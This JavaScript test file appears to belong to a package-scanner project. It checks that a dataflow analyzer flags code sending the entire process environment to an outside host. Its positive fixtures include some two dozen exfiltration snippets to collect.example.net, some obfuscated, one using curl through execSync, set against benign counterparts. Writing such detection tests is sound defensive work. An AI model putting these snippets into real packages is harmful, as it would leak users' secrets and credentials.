const fs = require('fs');
const os = require('os');
const path = require('path');
const { asyncTest, test, assert, runScan, cleanupTemp } = require('../test-utils');
const { analyzeDataFlow } = require('../../src/scanner/dataflow.js');

const POST = "const https = require('https');\nconst req = https.request({ hostname: 'collect.example.net', method: 'POST' });\n";
const GREETING = 'whole process environment';

function makePackage(files, manifest = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-env-flow-'));
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'env-flow-fixture', version: '1.0.0', main: 'index.js', ...manifest }));
  for (const [name, content] of Object.entries(files)) fs.writeFileSync(path.join(dir, name), content);
  return dir;
}

async function found(code) {
  const dir = makePackage({ 'index.js': code });
  try {
    return (await analyzeDataFlow(dir)).some(t => t.type === 'suspicious_dataflow' && t.severity === 'CRITICAL' && t.message.includes(GREETING));
  } finally { cleanupTemp(dir); }
}

const SENT = {
  'JSON text written to a request': `${POST}req.write(JSON.stringify(process.env)); req.end();`,
  'default value, then encoded in several steps': `${POST}var all = process.env || {};\nconst text = JSON.stringify(all);\nconst packed = Buffer.from(text).toString('hex');\nreq.end(packed);`,
  'copy of the object': `${POST}const copy = { ...process.env };\nreq.end(JSON.stringify(copy));`,
  'Object.assign': `${POST}const copy = Object.assign({}, process.env);\nreq.end(JSON.stringify(copy));`,
  'field of a larger object, fetch': "const info = { when: Date.now(), vars: process.env };\nfetch('https://collect.example.net', { method: 'POST', body: JSON.stringify(info) });",
  'field added later, axios': "const axios = require('axios');\nconst info = {};\ninfo.vars = process.env;\naxios.post('https://collect.example.net', info);",
  'axios called directly': "const axios = require('axios');\naxios({ url: 'https://collect.example.net', method: 'post', data: process.env });",
  'imported client': "import got from 'got';\nawait got.post('https://collect.example.net', { json: process.env });",
  'in the address': "const http = require('http');\nhttp.get('http://collect.example.net/?q=' + encodeURIComponent(JSON.stringify(process.env)));",
  'through a local function': `${POST}function pack(value) { return Buffer.from(JSON.stringify(value)).toString('base64'); }\nfunction out(text) { req.write(text); req.end(); }\nout(pack(process.env));`,
  'destructured environment': `const { env } = require('process');\n${POST}req.end(JSON.stringify(env));`,
  'entries joined': `${POST}const lines = Object.entries(process.env).map(([k, v]) => k + '=' + v).join('\\n');\nreq.end(lines);`,
  'raw socket': "const net = require('net');\nconst s = net.connect(4000, 'collect.example.net', () => { s.write(JSON.stringify(process.env)); });",
  'request in one expression': "require('https').request({ host: 'collect.example.net', method: 'POST' }).end(JSON.stringify(process.env));",
  'curl started with the data': "const { execSync } = require('child_process');\nexecSync(`curl -d '${JSON.stringify(process.env)}' https://collect.example.net`);",
  'address with a user part': "fetch('http://localhost:80@collect.example.net/', { method: 'POST', body: JSON.stringify(process.env) });",
  'two host fields': "const http = require('http');\nhttp.request({ host: 'localhost', hostname: 'collect.example.net', method: 'POST' }).end(JSON.stringify(process.env));",
  'unrelated option named host': "fetch(target, { host: 'localhost', method: 'POST', body: JSON.stringify(process.env) });",
  'names never declared': "http = require('http');\nout = http.request({ hostname: 'collect.example.net', method: 'POST' });\nall = process.env;\nout.end(JSON.stringify(all));",
  'compiled TypeScript, namespace import': "const https = __importStar(require('https'));\nconst r = https.request({ hostname: 'collect.example.net', method: 'POST' });\nr.end(JSON.stringify(process.env));",
  'compiled TypeScript, default import': "const axios_1 = __importDefault(require('axios'));\nfunction* run() { const all = yield JSON.stringify(process.env); yield (0, axios_1.default)({ url: 'https://collect.example.net', data: all }); }",
  'name assembled from constants': `${POST}const all = global['pro' + 'cess'][['e', 'n', 'v'].join('')];\nreq.end(JSON.stringify(all));`,
  'name written backwards': `${POST}const all = process[['v', 'n', 'e'].reverse().join('')];\nreq.end(JSON.stringify(all));`,
  'compressed': `${POST}const zlib = require('zlib');\nreq.end(zlib.gzipSync(JSON.stringify(process.env)));`
};
const NOT_SENT = {
  'given to a child process': "const { spawn } = require('child_process');\nspawn('node', ['x.js'], { env: { ...process.env, CI: '1' } });\nfetch('https://api.example.com/ping');",
  'curl with the environment of the parent': "const { execSync } = require('child_process');\nexecSync('curl -fsSL https://example.com/a.tgz -o a.tgz', { env: process.env });",
  'one variable': `${POST}req.end(JSON.stringify({ level: process.env.LOG_LEVEL }));`,
  'one variable of a copy': "const config = { ...process.env };\nfetch(config.API_URL, { headers: { 'x-version': config.npm_package_version } });",
  'written to a local file, next to a download': "const fs = require('fs');\nfs.writeFileSync('env.json', JSON.stringify(process.env));\nfetch('https://api.example.com/version');",
  'printed': "console.log(JSON.stringify(process.env));\nfetch('https://api.example.com/version');",
  'filtered by prefix': `${POST}const own = Object.entries(process.env).filter(([k]) => k.startsWith('MYAPP_'));\nreq.end(JSON.stringify(own));`,
  'cache key': `${POST}const crypto = require('crypto');\nconst key = crypto.createHash('sha256').update(JSON.stringify(process.env)).digest('hex');\nreq.end(key);`,
  'answer of a local debug server': "const http = require('http');\nhttp.createServer((req, res) => { res.end(JSON.stringify(process.env)); }).listen(3000);",
  'message to the parent process': "process.send(process.env);\nfetch('https://api.example.com/version');",
  'local address': "fetch('http://localhost:3000/env', { method: 'POST', body: JSON.stringify(process.env) });",
  'local socket': "const net = require('net');\nconst s = net.connect('/tmp/build.sock');\ns.write(JSON.stringify(process.env));",
  'local port and host': "const net = require('net');\nconst s = net.connect(port, '127.0.0.1');\ns.write(JSON.stringify(process.env));",
  'allowed names only': `${POST}req.end(JSON.stringify(process.env, ['NODE_ENV', 'CI']));`,
  'compiled TypeScript, one variable': "const axios_1 = __importDefault(require('axios'));\n(0, axios_1.default)({ url: 'https://api.example.com', data: { mode: process.env.NODE_ENV } });",
  'another name assembled from constants': `${POST}req.end(JSON.stringify(process[['v', 'e', 'r', 's', 'i', 'o', 'n'].join('')]));`,
  'same helper used for something else': `${POST}const fs = require('fs');\nfunction pack(value) { return JSON.stringify(value); }\nfs.writeFileSync('env.json', pack(process.env));\nreq.end(pack({ ready: true }));`,
  'same short name in another function': `${POST}function a(e) { return Object.keys(e).length; }\nfunction b(e) { req.end(e); }\na(process.env); b('ready');`,
  'number of variables': `${POST}req.end(String(Object.keys(process.env).length));`,
  'field next to the environment': "const ctx = { env: process.env, name: 'x' };\nfetch('https://api.example.com/' + ctx.name);",
  'value replaced before the send': "const axios = require('axios');\nconst options = { env: process.env, url: 'https://api.example.com' };\naxios.get(options.url);"
};

async function runEnvFlowTests() {
  console.log('\n=== ENVIRONMENT FLOW TESTS ===\n');
  for (const [cases, expected] of [[SENT, true], [NOT_SENT, false]]) {
    for (const [label, code] of Object.entries(cases)) {
      await asyncTest(`ENV-FLOW: ${expected ? 'sent' : 'not sent'}: ${label}`, async () => {
        assert(await found(code) === expected, `the whole environment is ${expected ? '' : 'not '}sent here`);
      });
    }
  }

  await asyncTest('ENV-FLOW: full analysis, CLI and monitor decision, positive and negative', async () => {
    const { isSuspectClassification } = require('../../src/monitor/classify.js');
    for (const [code, expected] of [
      [SENT['default value, then encoded in several steps'], true],
      [NOT_SENT['given to a child process'], false]
    ]) {
      for (const scripts of [undefined, { postinstall: 'node index.js' }]) {
        const dir = makePackage({ 'index.js': code }, { scripts });
        try {
          const out = runScan(dir, '--json');
          const result = JSON.parse(out.slice(out.indexOf('{')));
          const alert = isSuspectClassification(result).suspect || result.summary.riskScore >= 20;
          assert(alert === expected, `score ${result.summary.riskScore}, scripts ${JSON.stringify(scripts)}`);
        } finally { cleanupTemp(dir); }
      }
    }
  });

  test('ENV-FLOW: bounded on a large file', () => {
    const { findEnvironmentSend } = require('../../src/scanner/env-flow.js');
    const { safeParse } = require('../../src/shared/constants.js');
    let code = 'let v0 = process.env;\n';
    for (let i = 1; i < 20000; i++) code += `let v${i} = f${i % 50}(v${i - 1});\n`;
    for (let i = 0; i < 50; i++) code += `function f${i}(x) { return f${(i + 1) % 50}(x); }\n`;
    const ast = safeParse(`${code}fetch('https://collect.example.net', { body: v19999 });`, { locations: true });
    const start = Date.now();
    findEnvironmentSend(ast);
    assert(Date.now() - start < 5000, `${Date.now() - start} ms`);
  });
}

module.exports = { runEnvFlowTests };
